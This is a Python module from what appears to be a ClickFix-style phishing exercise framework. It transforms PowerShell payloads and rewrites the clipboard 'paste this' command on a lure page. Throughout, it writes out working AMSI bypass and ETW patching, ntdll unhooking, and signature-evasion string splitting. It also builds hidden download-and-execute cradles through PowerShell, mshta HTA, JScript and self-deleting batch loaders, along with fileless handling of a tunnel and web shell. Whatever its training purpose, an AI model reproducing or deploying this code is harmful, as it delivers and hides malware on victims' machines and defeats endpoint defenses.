"""PowerShell transform pipeline: evasion, weaponization, difficulty, and cradle manipulation."""
import base64
import gzip
import random
import re
import string

from . import state


# ── Evasion constants ────────────────────────────────────────────────────
_AMSI_BYPASS = (
    "try{$t=[Ref].Assembly.GetType(('System.Management.Automation.'"
    "+[char]65+'msi'+[char]85+'tils'));"
    "$f=$t.GetField(([char]97+'msiInit'+[char]70+'ailed'),"
    "'NonPublic,Static');$f.SetValue($null,$true)}catch{}\n"
)

_ETW_PATCH = (
    "try{[Reflection.Assembly]::LoadWithPartialName('System.Core')|Out-Null;"
    "$p=[Ref].Assembly.GetType('System.Management.Automation.Tracing."
    "PSEtwLogProvider').GetField('etwProvider','NonPublic,Static')"
    ".GetValue($null);[System.Diagnostics.Eventing.EventProvider]"
    ".GetField('m_enabled','NonPublic,Instance').SetValue($p,0)}catch{}\n"
)

_MASQ_DIR = '$env:LOCALAPPDATA\\Microsoft\\WindowsServices'


# ── Weaponization constants ──────────────────────────────────────────────
_UNHOOK_ROUTINE = r'''function Restore-Ntdll {
  try {
    if (-not ('NtdllPatch' -as [type])) {
      Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class NtdllPatch {
  [DllImport("kernel32.dll", SetLastError = true)]
  public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
  public static bool Unprotect(IntPtr addr, int size) {
    uint old;
    return VirtualProtect(addr, (UIntPtr)(uint)size, 0x40, out old);
  }
  public static bool Reprotect(IntPtr addr, int size) {
    uint old;
    return VirtualProtect(addr, (UIntPtr)(uint)size, 0x20, out old);
  }
}
'@
    }
    $proc = [System.Diagnostics.Process]::GetCurrentProcess()
    $mod = $proc.Modules | Where-Object { $_.ModuleName -eq 'ntdll.dll' } | Select-Object -First 1
    if (-not $mod) { return }
    $base = $mod.BaseAddress
    $disk = [IO.File]::ReadAllBytes("$env:SystemRoot\System32\ntdll.dll")
    $e_lfanew = [Runtime.InteropServices.Marshal]::ReadInt32($base, 0x3C)
    $numSec = [Runtime.InteropServices.Marshal]::ReadInt16($base, $e_lfanew + 6)
    $optSize = [Runtime.InteropServices.Marshal]::ReadInt16($base, $e_lfanew + 20)
    $secOff = $e_lfanew + 24 + $optSize
    for ($i = 0; $i -lt $numSec; $i++) {
      $off = $secOff + ($i * 40)
      $nb = New-Object byte[] 8
      [Runtime.InteropServices.Marshal]::Copy([IntPtr]::Add($base, $off), $nb, 0, 8)
      if ([Text.Encoding]::ASCII.GetString($nb).Trim([char]0) -ne '.text') { continue }
      $vsize = [Runtime.InteropServices.Marshal]::ReadInt32($base, $off + 8)
      $vaddr = [Runtime.InteropServices.Marshal]::ReadInt32($base, $off + 12)
      $d_lfanew = [BitConverter]::ToInt32($disk, 0x3C)
      $d_numSec = [BitConverter]::ToInt16($disk, $d_lfanew + 6)
      $d_optSize = [BitConverter]::ToInt16($disk, $d_lfanew + 20)
      $d_secOff = $d_lfanew + 24 + $d_optSize
      for ($j = 0; $j -lt $d_numSec; $j++) {
        $doff = $d_secOff + ($j * 40)
        if ([Text.Encoding]::ASCII.GetString($disk, $doff, 8).Trim([char]0) -ne '.text') { continue }
        $dsize = [BitConverter]::ToInt32($disk, $doff + 8)
        $draw = [BitConverter]::ToInt32($disk, $doff + 20)
        $n = [Math]::Min($vsize, $dsize)
        if ($n -le 0) { return }
        $target = [IntPtr]::Add($base, $vaddr)
        $clean = New-Object byte[] $n
        [Array]::Copy($disk, $draw, $clean, 0, $n)
        if ([NtdllPatch]::Unprotect($target, $n)) {
          [Runtime.InteropServices.Marshal]::Copy($clean, 0, $target, $n)
          [NtdllPatch]::Reprotect($target, $n) | Out-Null
        }
        return
      }
    }
  } catch {}
}
Restore-Ntdll
'''

_MITIGATION_ROUTINE = r'''function Start-ProtectedProcess {
  param([string]$Exe, [string]$Arguments)
  try {
    if (-not ('ProtectedLaunch' -as [type])) {
      Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class ProtectedLaunch {
  [StructLayout(LayoutKind.Sequential)]
  struct STARTUPINFO {
    public int cb;
    public IntPtr lpReserved, lpDesktop, lpTitle;
    public int lpX, lpY, lpXSize, lpYSize, lpXCountChars, lpYCountChars, lpFillAttribute, dwFlags;
    public short wShowWindow, cbReserved2;
    public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
  }
  [StructLayout(LayoutKind.Sequential)]
  struct STARTUPINFOEX {
    public STARTUPINFO si;
    public IntPtr lpAttributeList;
  }
  [StructLayout(LayoutKind.Sequential)]
  struct PROCESS_INFORMATION {
    public IntPtr hProcess, hThread;
    public int dwProcessId, dwThreadId;
  }
  [StructLayout(LayoutKind.Sequential)]
  struct SECURITY_ATTRIBUTES {
    public int nLength;
    public IntPtr lpSecurityDescriptor, bInheritHandle;
  }
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern bool InitializeProcThreadAttributeList(IntPtr list, int count, int flags, ref IntPtr size);
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern bool UpdateProcThreadAttribute(IntPtr list, uint flags, IntPtr attribute, ref long value, IntPtr size, IntPtr prev, IntPtr retSize);
  [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
  static extern bool CreateProcess(IntPtr app, IntPtr cmd, ref SECURITY_ATTRIBUTES pa, ref SECURITY_ATTRIBUTES ta, bool inherit, uint flags, IntPtr env, string cwd, ref STARTUPINFOEX si, out PROCESS_INFORMATION pi);
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern void DeleteProcThreadAttributeList(IntPtr list);
  [DllImport("kernel32.dll", SetLastError = true)]
  static extern bool CloseHandle(IntPtr handle);
  public static int Start(string exe, string args) {
    long policy = 0x100000000000; // BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON
    IntPtr size = IntPtr.Zero;
    InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
    IntPtr list = Marshal.AllocHGlobal(size);
    IntPtr cmd = Marshal.StringToHGlobalUni(exe + " " + args);
    try {
      if (!InitializeProcThreadAttributeList(list, 1, 0, ref size)) return -1;
      if (!UpdateProcThreadAttribute(list, 0, (IntPtr)0x20007, ref policy, (IntPtr)8, IntPtr.Zero, IntPtr.Zero)) return -1;
      STARTUPINFOEX si = new STARTUPINFOEX();
      si.si.cb = Marshal.SizeOf(typeof(STARTUPINFOEX));
      si.lpAttributeList = list;
      SECURITY_ATTRIBUTES sa = new SECURITY_ATTRIBUTES();
      sa.nLength = Marshal.SizeOf(typeof(SECURITY_ATTRIBUTES));
      PROCESS_INFORMATION pi;
      if (!CreateProcess(IntPtr.Zero, cmd, ref sa, ref sa, false, 0x08080000, IntPtr.Zero, null, ref si, out pi)) return -1;
      CloseHandle(pi.hProcess);
      CloseHandle(pi.hThread);
      return pi.dwProcessId;
    } finally {
      DeleteProcThreadAttributeList(list);
      Marshal.FreeHGlobal(list);
      Marshal.FreeHGlobal(cmd);
    }
  }
}
'@
    }
    [ProtectedLaunch]::Start($Exe, $Arguments) | Out-Null
  } catch {
    Start-Process $Exe -ArgumentList $Arguments -WindowStyle Hidden
  }
}
'''


# ── Regex constants for cradle parsing ───────────────────────────────────
_CRADLE_RE = re.compile(r'let PAYLOAD_COMMAND = `[^`]+`;')
_ATTACK_MODE_RE = re.compile(r"let ATTACK_MODE = '[^']+';")
_STAGE1_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/stage1\.ps1)""")
_STAGE0_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/stage0\.ps1)""")
_STAGE1_HTA_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/stage1\.hta)""")
_LOADER_JS_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/loader\.js)""")
_RUN_CMD_URL_RE = re.compile(r"""(https?://[^\s"']+/ttx/run\.cmd)""")
_ENC_PAYLOAD_RE = re.compile(r'-e(?:nc)?\s+([A-Za-z0-9+/=]+)')
_PARAM_LEAD_RE = re.compile(
    r'\A(?:\s|#[^\n]*\n|<#.*?#>)*param\s*\(', re.DOTALL | re.IGNORECASE,
)


# ── Comment stripping ───────────────────────────────────────────────────
def _strip_ps1_comments(text):
    """Remove PowerShell comments (full-line and block) from script text.

    Preserves content inside here-strings (@'...'@ and @"..."@) where
    characters like # are literal data, not comment markers.
    """
    text = re.sub(r'<#.*?#>', '', text, flags=re.DOTALL)
    lines = []
    in_here_string = False
    here_close = None
    for line in text.splitlines():
        stripped = line.strip()
        if in_here_string:
            lines.append(line)
            if stripped == here_close:
                in_here_string = False
            continue
        if stripped.endswith("@'") or stripped == "@'":
            in_here_string = True
            here_close = "'@"
            lines.append(line)
            continue
        if stripped.endswith('@"') or stripped == '@"':
            in_here_string = True
            here_close = '"@'
            lines.append(line)
            continue
        if stripped.startswith('#'):
            continue
        if not stripped:
            continue
        lines.append(line)
    return '\n'.join(lines) + '\n' if lines else ''


# ── File discovery ──────────────────────────────────────────────────────
def _ps1_files():
    """Return all .ps1 files under ROOT, excluding the generated stage0 loader."""
    return [p for p in state.ROOT.glob('**/*.ps1') if p.name != 'stage0.ps1']


# ── Difficulty transforms ───────────────────────────────────────────────
def _apply_hard_mode():
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if not orig.exists():
            orig.write_text(ps1.read_text())
        stripped = _strip_ps1_comments(orig.read_text())
        ps1.write_text(stripped)


def _revert_hard_mode():
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if orig.exists():
            ps1.write_text(orig.read_text())
            orig.unlink()


def _rand_var():
    return ''.join(random.choices(string.ascii_lowercase, k=random.randint(2, 5)))


def _obfuscate_ps1(text):
    """Compress, base64-encode, and wrap in an obfuscated GZip+IEX decoder."""
    stripped = _strip_ps1_comments(text)
    compressed = gzip.compress(stripped.encode('utf-8'))
    encoded = base64.b64encode(compressed).decode('ascii')

    names = set()
    while len(names) < 3:
        names.add(_rand_var())
    v = list(names)

    chunks, i = [], 0
    while i < len(encoded):
        size = random.randint(40, 80)
        chunks.append(encoded[i:i + size])
        i += size

    lines = [f"${v[0]}=''"]
    for c in chunks:
        lines.append(f"${v[0]}+='{c}'")

    lines += [
        f"${v[1]}=[Convert]::FromBase64String(${v[0]})",
        f"${v[2]}=New-Object IO.MemoryStream(,${v[1]})",
        f"${v[1]}=New-Object IO.Compression.GZipStream(${v[2]},"
        "[IO.Compression.CompressionMode]::Decompress)",
        f"${v[2]}=New-Object IO.StreamReader(${v[1]})",
        f"Invoke-Expression ${v[2]}.ReadToEnd()",
    ]
    return '\n'.join(lines) + '\n'


# ── Evasion transforms ──────────────────────────────────────────────────
def _evasion_header():
    """Return the evasion pre-execution header (never obfuscated)."""
    f = state._payload_flags
    sf = state._staging_flags
    if not f['amsi'] and not f['etw'] and not sf['jitter']:
        return ''
    parts = []
    if sf['jitter']:
        parts.append('Start-Sleep -Seconds (Get-Random -Minimum 30 -Maximum 120)')
    if f['amsi'] or f['etw']:
        parts.append(_AMSI_BYPASS.rstrip('\n'))
        parts.append('[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12')
    if f['etw']:
        parts.append(_ETW_PATCH.rstrip('\n'))
    if f['amsi'] or f['etw']:
        parts.append(
            f'$_evDir="{_MASQ_DIR}";'
            'if(-not(Test-Path $_evDir))'
            '{New-Item -ItemType Directory -Path $_evDir -Force|Out-Null}'
        )
    return '\n'.join(parts) + '\n'


def _evasion_body_transforms(text):
    """Apply evasion body transforms that get obfuscated alongside the script."""
    f = state._payload_flags
    if not (f['amsi'] or f['etw'] or f['strings']):
        return text
    if f['amsi'] or f['etw']:
        text = re.sub(
            r'Invoke-WebRequest\s+-Uri\s+(\$\w+)\s+-OutFile\s+(\$\w+)\s+-UseBasicParsing',
            r"$_wc=New-Object Net.WebClient;$_df=('{0}{1}'-f'Download','File');$_wc.$_df(\1,\2)",
            text,
        )
        text = re.sub(
            r'(\$File\s*=\s*")\$env:PUBLIC\\([^"]*)"',
            lambda m: f'{m.group(1)}$_evDir\\{m.group(2)}"',
            text,
        )
        text = text.replace('-ExecutionPolicy Bypass', '-ep Bypass')
    if f['strings']:
        text = _string_break_ps1(text)
    return text


def _string_break_ps1(text):
    """Break well-known cmdlet names via format-string operator to defeat static signatures."""
    replacements = [
        ('Invoke-WebRequest', "& ('{0}{1}'-f'Invoke-Web','Request')"),
        ('Invoke-RestMethod', "& ('{0}{1}'-f'Invoke-Rest','Method')"),
        ('DownloadString', "('{0}{1}'-f'Download','String')"),
        ('DownloadFile', "('{0}{1}'-f'Download','File')"),
        ('Start-Process', "& ('{0}{1}'-f'Start-Proc','ess')"),
        ('Invoke-Expression', "& ('{0}{1}'-f'Invoke-Exp','ression')"),
        ('Net.WebClient', "('{0}{1}'-f'Net.Web','Client')"),
    ]
    for original, replacement in replacements:
        text = text.replace(original, replacement)
    return text


# ── Weaponization transforms ────────────────────────────────────────────
def _find_param_end(source):
    """Return the index just past a leading param() block, or 0 if there is none."""
    lead = _PARAM_LEAD_RE.match(source)
    if not lead:
        return 0
    i = lead.end() - 1
    depth = 0
    quote = None
    while i < len(source):
        c = source[i]
        if quote:
            if c == quote:
                nxt = source[i + 1] if i + 1 < len(source) else ''
                if nxt == quote:
                    i += 1
                else:
                    quote = None
            elif c == '`' and quote == '"':
                i += 1
        elif c in ('"', "'"):
            quote = c
        elif c == '(':
            depth += 1
        elif c == ')':
            depth -= 1
            if depth == 0:
                return i + 1
        i += 1
    return 0


def _insert_header(source, header):
    """Insert *header* after any leading param() block (or at the top)."""
    if not header:
        return source
    end = _find_param_end(source)
    if end:
        return source[:end] + '\n' + header + source[end:]
    return header + source


def _weapon_header():
    """Return the weaponization pre-execution header (never obfuscated)."""
    f = state._payload_flags
    parts = []
    if f['unhook']:
        parts.append(_UNHOOK_ROUTINE.rstrip('\n'))
    if f['mitigation']:
        parts.append(_MITIGATION_ROUTINE.rstrip('\n'))
    return '\n'.join(parts) + '\n' if parts else ''


def _weapon_body_transforms(text):
    """Rewrite PowerShell child launches to use the protected launcher."""
    if not state._payload_flags['mitigation']:
        return text
    text = re.sub(
        r"Start-Process\s+'powershell\.exe'\s+-WindowStyle\s+Hidden\s+-ArgumentList\s+(.+)$",
        r"Start-ProtectedProcess 'powershell.exe' \1",
        text, flags=re.MULTILINE,
    )
    text = re.sub(
        r'Start-Process\s+powershell\.exe\s+-ArgumentList\s+(\$\w+)\s+-WindowStyle\s+Hidden',
        r"Start-ProtectedProcess 'powershell.exe' \1",
        text,
    )
    text = text.replace('-ExecutionPolicy Bypass', '-ep Bypass')
    return text


def _fileless_cloudflared_transform(text, filepath):
    """Rewrite scripts to minimize disk artifacts when fileless mode is on."""
    if not state._payload_flags['fileless']:
        return text
    name = filepath.name if hasattr(filepath, 'name') else str(filepath)
    parent = str(filepath.parent.name) if hasattr(filepath, 'parent') else ''

    if name == 'stage1.ps1':
        text = text.replace(
            "$PayloadPath = \"$env:PUBLIC\\WindowsVerification.ps1\"",
            "$PayloadPath = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.ps1')",
        )
        text = re.sub(
            r"Beacon 'persist'\n.*?Beacon 'done'",
            "Beacon 'done'",
            text, flags=re.DOTALL,
        )
        text = text.replace(
            "Beacon 'first-exec'\n",
            "Beacon 'first-exec'\n"
        )
        text = re.sub(
            r"(Start-Process 'powershell\.exe' -WindowStyle Hidden -ArgumentList .+)\n",
            r"\1\n"
            "Start-Sleep -Seconds 10; Remove-Item $PayloadPath -ErrorAction SilentlyContinue\n",
            text,
        )
        return text

    if name == 'rmm.ps1':
        text = text.replace(
            '$Log = "$env:PUBLIC\\WindowsVerification.log"',
            "$Log = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.log')",
        )
        text = text.replace(
            '$InstallPath = "$env:PUBLIC\\rmm-$Tool.ps1"',
            "$InstallPath = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.tmp')",
        )
        text = text.replace(
            '. $InstallPath',
            ". $InstallPath\n"
            "Remove-Item $InstallPath -ErrorAction SilentlyContinue\n"
            "Remove-Item $Log -ErrorAction SilentlyContinue",
        )
        return text

    if 'cloudflared' not in parent:
        return text

    text = text.replace(
        '$File  = "$env:PUBLIC\\cloudflared.exe"',
        "$File  = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.exe')",
    )
    text = text.replace(
        '$LogFile = "$env:PUBLIC\\cloudflared-tunnel.log"',
        "$LogFile = Join-Path $env:TEMP ([System.IO.Path]::GetRandomFileName() + '.log')",
    )
    text = text.replace(
        'Start-Process $File -ArgumentList',
        '$proc = Start-Process $File -ArgumentList',
    )
    text = text.replace(
        '-RedirectStandardError $LogFile',
        '-RedirectStandardError $LogFile -PassThru',
    )
    text = text.replace(
        "Get-Process -Name $Check -ErrorAction SilentlyContinue",
        "Get-Process -Id $proc.Id -ErrorAction SilentlyContinue",
    )
    text = text.replace(
        "Add-Content $Log \"$(Get-Date -f s)  launched $Desc\"",
        "Add-Content $Log \"$(Get-Date -f s)  launched $Desc\"\n"
        "Start-Sleep -Seconds 2; Remove-Item $File -ErrorAction SilentlyContinue",
    )
    text = text.replace(
        "if ($TunnelUrl) {",
        "Remove-Item $LogFile -ErrorAction SilentlyContinue\nif ($TunnelUrl) {",
    )

    if 'webshell' in parent:
        text = text.replace(
            'Set-Content -Path $HtmlPath -Value $HtmlContent -Encoding UTF8\n'
            'Add-Content $Log "$(Get-Date -f s)  wrote web shell page"',
            'Add-Content $Log "$(Get-Date -f s)  web shell page kept in memory"',
        )
        text = text.replace(
            "$html = [IO.File]::ReadAllText($htmlFile)",
            "$html = $env:_SHELL_HTML",
        )
        text = text.replace(
            'Set-Content -Path $ShellPath -Value $ShellContent -Encoding UTF8\n'
            'Add-Content $Log "$(Get-Date -f s)  wrote web shell listener"',
            'Add-Content $Log "$(Get-Date -f s)  web shell listener kept in memory"',
        )
        text = text.replace(
            "Beacon 'cloudflared-shell-launch'\n"
            'Start-Process powershell -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$ShellPath`"" -WindowStyle Hidden',
            "$env:_SHELL_HTML = $HtmlContent\n"
            "Beacon 'cloudflared-shell-launch'\n"
            "$ShellBytes = [Text.Encoding]::Unicode.GetBytes($ShellContent)\n"
            "$ShellEnc = [Convert]::ToBase64String($ShellBytes)\n"
            'Start-Process powershell -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $ShellEnc" -WindowStyle Hidden',
        )

    return text


# ── Cradle manipulation ─────────────────────────────────────────────────
def _launch_diagnostics(payload_command):
    """Describe the supported paste target and length budget for a clipboard value."""
    length = len(payload_command)
    within_budget = length <= state.RUN_DIALOG_COMMAND_LIMIT
    if within_budget:
        message = (
            f'Windows Run command is {length}/{state.RUN_DIALOG_COMMAND_LIMIT} characters; '
            'end-to-end Windows validation is still required.'
        )
    else:
        message = (
            f'Windows Run command is {length}/{state.RUN_DIALOG_COMMAND_LIMIT} characters '
            'and may be truncated. This configuration is not Run-compatible.'
        )
    return {
        'target': 'windows-run',
        'command_length': length,
        'command_limit': state.RUN_DIALOG_COMMAND_LIMIT,
        'within_budget': within_budget,
        'validated': False,
        'message': message,
        'unsupported_targets': ['cmd', 'windows-powershell', 'powershell-7'],
    }


def _current_launch_diagnostics():
    """Return launch metadata for the clipboard command currently being served."""
    index = state.ROOT / 'index.html'
    fallback = {
        'target': 'windows-run',
        'command_length': 0,
        'command_limit': state.RUN_DIALOG_COMMAND_LIMIT,
        'within_budget': False,
        'validated': False,
        'unsupported_targets': ['cmd', 'windows-powershell', 'powershell-7'],
    }
    if not index.exists():
        return {
            **fallback,
            'message': 'Participant page is unavailable; launch compatibility is unknown.',
        }
    match = _CRADLE_RE.search(index.read_text())
    if not match:
        return {
            **fallback,
            'message': 'Clipboard command was not found; launch compatibility is unknown.',
        }
    payload_command = match.group().split('`', 2)[1]
    return _launch_diagnostics(payload_command)


def _current_stage1_url(cradle_text):
    """Extract the stage1 URL from a cradle line (ps1, stage0, hta, or -enc form)."""
    m = _STAGE1_URL_RE.search(cradle_text)
    if m:
        return m.group(1)
    m = _STAGE0_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('stage0.ps1', 'stage1.ps1')
    m = _STAGE1_HTA_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('stage1.hta', 'stage1.ps1')
    m = _LOADER_JS_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('loader.js', 'stage1.ps1')
    m = _RUN_CMD_URL_RE.search(cradle_text)
    if m:
        return m.group(1).replace('run.cmd', 'stage1.ps1')
    m = _ENC_PAYLOAD_RE.search(cradle_text)
    if m:
        try:
            decoded = base64.b64decode(m.group(1)).decode('utf-16-le')
            url_m = _STAGE1_URL_RE.search(decoded)
            if url_m:
                return url_m.group(1)
            url_m = _STAGE0_URL_RE.search(decoded)
            if url_m:
                return url_m.group(1).replace('stage0.ps1', 'stage1.ps1')
        except Exception:
            pass
    return None


def _obfuscate_cradle_download(url):
    """Build an obfuscated download expression that evades IEX+WebClient regex patterns."""
    return (
        "$c=('{0}{1}'-f'Net.Web','Client');"
        "$w=New-Object $c;"
        "$m=('{0}{1}'-f'Download','String');"
        f"$w.$m('{url}')"
    )


def _obfuscate_cradle_execute(download_expr):
    """Wrap a download expression in an obfuscated execution sink."""
    return f"& ('{'{'}0{'}'}{{1}}'-f'Invoke-Exp','ression') $({download_expr})"


def _generate_stage0(stage1_url):
    """Generate a small loader script that sets up evasion then downloads stage1."""
    pf = state._payload_flags
    sf = state._staging_flags
    parts = []
    parts.append(
        '[Net.ServicePointManager]::SecurityProtocol='
        '[Net.SecurityProtocolType]::Tls12'
    )
    if pf['amsi']:
        parts.append(_AMSI_BYPASS.rstrip('\n'))
    if sf['jitter']:
        parts.append(
            'Start-Sleep -Seconds (Get-Random -Minimum 30 -Maximum 120)'
        )
    if pf['etw']:
        parts.append(_ETW_PATCH.rstrip('\n'))
    download = _obfuscate_cradle_download(stage1_url)
    execute = _obfuscate_cradle_execute(download)
    parts.append(execute)
    return '\n'.join(parts) + '\n'


def _remove_stage0():
    for suffix in ('.ps1', '.ps1.orig'):
        p = state.ROOT / ('stage0' + suffix)
        if p.exists():
            p.unlink()


def _generate_loader_js(download_url):
    """Generate a JScript loader that downloads and executes PowerShell via env var."""
    return (
        'var x=new ActiveXObject("MSXML2.XMLHTTP");\n'
        f'x.open("GET","{download_url}",false);\n'
        'x.send();\n'
        'var sh=new ActiveXObject("WScript.Shell");\n'
        'var env=sh.Environment("Process");\n'
        'env.Item("P")=x.responseText;\n'
        'sh.Run("powershell -w 1 -ep bypass -c iex($env:P)",0);\n'
    )


def _remove_loader_js():
    p = state.ROOT / 'loader.js'
    if p.exists():
        p.unlink()


def _generate_run_cmd(download_url):
    """Generate a batch file that downloads and runs the payload via PowerShell."""
    return (
        '@echo off\r\n'
        f'powershell -w 1 -ep bypass -c "iwr \'{download_url}\' -useb | iex"\r\n'
        'del %~f0\r\n'
    )


def _remove_run_cmd():
    p = state.ROOT / 'run.cmd'
    if p.exists():
        p.unlink()


def _write_stage1_hta(url, needs_stage0):
    """Serve stage1.hta: a VBScript wrapper that runs the PowerShell cradle via mshta."""
    if needs_stage0:
        download_url = url.replace('stage1.ps1', 'stage0.ps1')
    else:
        download_url = url
    cmd = f'iwr {download_url} -useb | iex'
    enc = base64.b64encode(cmd.encode('utf-16-le')).decode()
    hta = (
        '<html>\n<head>\n'
        '<HTA:APPLICATION ID="ttx" SHOWINTASKBAR="no" WINDOWSTATE="minimize" />\n'
        '</head>\n<body>\n'
        '<script language="VBScript">\n'
        f'CreateObject("WScript.Shell").Run "powershell -w hidden -enc {enc}", 0, False\n'
        'window.close()\n'
        '</script>\n</body>\n</html>\n'
    )
    (state.ROOT / 'stage1.hta').write_text(hta)


def _remove_stage1_hta():
    hta = state.ROOT / 'stage1.hta'
    if hta.exists():
        hta.unlink()


def _apply_cradle_evasion():
    """Rewrite the clipboard cradle in the participant page for the current evasion flags."""
    index = state.ROOT / 'index.html'
    if not index.exists():
        return
    html = index.read_text()
    m = _CRADLE_RE.search(html)
    if not m:
        return
    url = _current_stage1_url(m.group())
    if not url:
        return

    needs_stage0 = (
        state._payload_flags['amsi']
        or state._payload_flags['etw']
        or state._staging_flags['cradle']
        or state._staging_flags['jitter']
    )

    if needs_stage0:
        (state.ROOT / 'stage0.ps1').write_text(_generate_stage0(url))
    else:
        _remove_stage0()

    if state._delivery_method == 'termfix':
        _remove_loader_js()
        _remove_run_cmd()
        _remove_stage1_hta()
        if needs_stage0:
            cmd = _generate_stage0(url).rstrip('\n')
            _remove_stage0()
        else:
            cmd = f'iwr {url} -useb | iex'
        enc = base64.b64encode(cmd.encode('utf-16-le')).decode()
        new_line = f'let PAYLOAD_COMMAND = `powershell -w 1 -e {enc}`;'
    elif state._delivery_method == 'lolbin':
        _remove_loader_js()
        _remove_run_cmd()
        _write_stage1_hta(url, needs_stage0)
        hta_url = url.replace('stage1.ps1', 'stage1.hta')
        new_line = f'let PAYLOAD_COMMAND = `mshta {hta_url}`;'
    else:
        _remove_loader_js()
        _remove_run_cmd()
        _remove_stage1_hta()
        if needs_stage0:
            stage0_url = url.replace('stage1.ps1', 'stage0.ps1')
            new_line = (
                'let PAYLOAD_COMMAND = '
                f'`powershell -w hidden -c "iwr {stage0_url} -useb | iex"`;'
            )
        else:
            new_line = (
                'let PAYLOAD_COMMAND = '
                f'`powershell -w hidden -c "iwr {url} -useb | iex"`;'
            )
    html = html[:m.start()] + new_line + html[m.end():]
    mode = state._delivery_method if state._delivery_method in ('clickfix', 'termfix') else 'clickfix'
    mode_line = f"let ATTACK_MODE = '{mode}';"
    html = _ATTACK_MODE_RE.sub(mode_line, html)
    index.write_text(html)
    launch = _launch_diagnostics(new_line.split('`', 2)[1])
    print(f"[launch] {launch['message']}", flush=True)


# ── Lure switching ──────────────────────────────────────────────────────
def switch_lure(template_id):
    """Switch the served lure page to a different template.

    Returns (success: bool, message: str).
    """
    if template_id not in state.LURE_TEMPLATES:
        return False, f'Unknown template "{template_id}". Available: {", ".join(sorted(state.LURE_TEMPLATES))}'
    meta = state.LURE_TEMPLATES[template_id]
    src = state.LURES / meta['file']
    if not src.exists():
        return False, f'Template file missing: {meta["file"]}'
    index = state.ROOT / 'index.html'
    old_url = None
    if index.exists():
        m = _CRADLE_RE.search(index.read_text())
        if m:
            old_url = _current_stage1_url(m.group())
    src_html = src.read_text()
    if old_url:
        m = _CRADLE_RE.search(src_html)
        if m:
            new_line = (
                'let PAYLOAD_COMMAND = '
                f'`powershell -w hidden -c "iwr {old_url} -useb | iex"`;'
            )
            src_html = src_html[:m.start()] + new_line + src_html[m.end():]
    index.write_text(src_html)
    state._lure_template = template_id
    _apply_all_transforms()
    return True, f'Switched to {meta["name"]}'


# ── Master transform pipeline ───────────────────────────────────────────
def _apply_all_transforms():
    """Apply current delivery + staging + payload + difficulty to all served .ps1 files and the clipboard cradle."""
    if state._delivery_method == 'termfix':
        state._payload_flags['amsi'] = False
        state._payload_flags['etw'] = False
    transforms_active = (
        any(state._payload_flags.values())
        or any(state._staging_flags.values())
        or state._delivery_method != 'clickfix'
        or state._difficulty != 'normal'
    )
    if not transforms_active:
        _revert_hard_mode()
        _apply_cradle_evasion()
        return
    for ps1 in _ps1_files():
        orig = ps1.with_suffix('.ps1.orig')
        if not orig.exists():
            orig.write_text(ps1.read_text())
        source = orig.read_text()
        source = _fileless_cloudflared_transform(source, ps1)
        source = _weapon_body_transforms(source)
        source = _evasion_body_transforms(source)
        header = _weapon_header() + _evasion_header()
        source = _insert_header(source, header)
        is_module_installer = ps1.parent != state.ROOT and ps1.name == 'install.ps1'
        if state._difficulty == 'hard':
            source = _strip_ps1_comments(source)
        elif state._difficulty == 'extra-hard':
            if is_module_installer:
                source = _strip_ps1_comments(source)
            else:
                source = _obfuscate_ps1(source)
        ps1.write_text(source)
    _apply_cradle_evasion()


def _clear_orig_files():
    """Remove stale .orig backups after a tool switch regenerates files."""
    for orig in state.ROOT.glob('**/*.ps1.orig'):
        orig.unlink()
